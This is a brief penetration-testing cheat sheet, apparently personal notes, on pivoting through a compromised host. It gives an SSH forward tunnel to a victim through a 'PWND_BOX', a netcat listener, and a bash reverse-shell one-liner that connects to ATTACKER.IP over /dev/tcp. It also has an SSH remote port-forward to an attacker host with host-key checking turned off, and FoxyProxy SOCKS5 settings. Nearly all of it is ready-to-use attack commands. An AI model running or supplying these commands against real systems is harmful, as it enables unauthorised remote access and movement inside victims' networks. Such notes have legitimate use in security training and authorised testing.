# SSH Forward Tunneling
  * ```bash ssh -N -L PORT:VICITIM_IP:22 KNOWN_USER@PWND_BOX```

# SSH Reverse Tunneling
  * start a netcat listener ```bash nc -lvnp PORT```

  * Invoke Reverse Shell ```bash bash -i >&/dev/tcp/ATTACKER.IP/ATTACKER.PORT 0>&1```

  * Check netcat listener for a connection

# Port Forwarding 
  * ```bash ssh -o StrictHostKeyChecking=no -T -R LPORT:localhost:WebserverPort; no_passwd_user@ATTACKER.IP -i  no_passwd_user```  

# SOCKS5 Proxy
  * A SOCKS5 proxy is a private alternative to a VPN that protects the traffic within a specific source, such as an application.
  * Install FoxyProxy on Firefox
  * Set IP to 127.0.0.1
  * Set port (can be any dynamic port, i use 4242)
  * Save and run profile, will now be routed through localhost, port 4242 

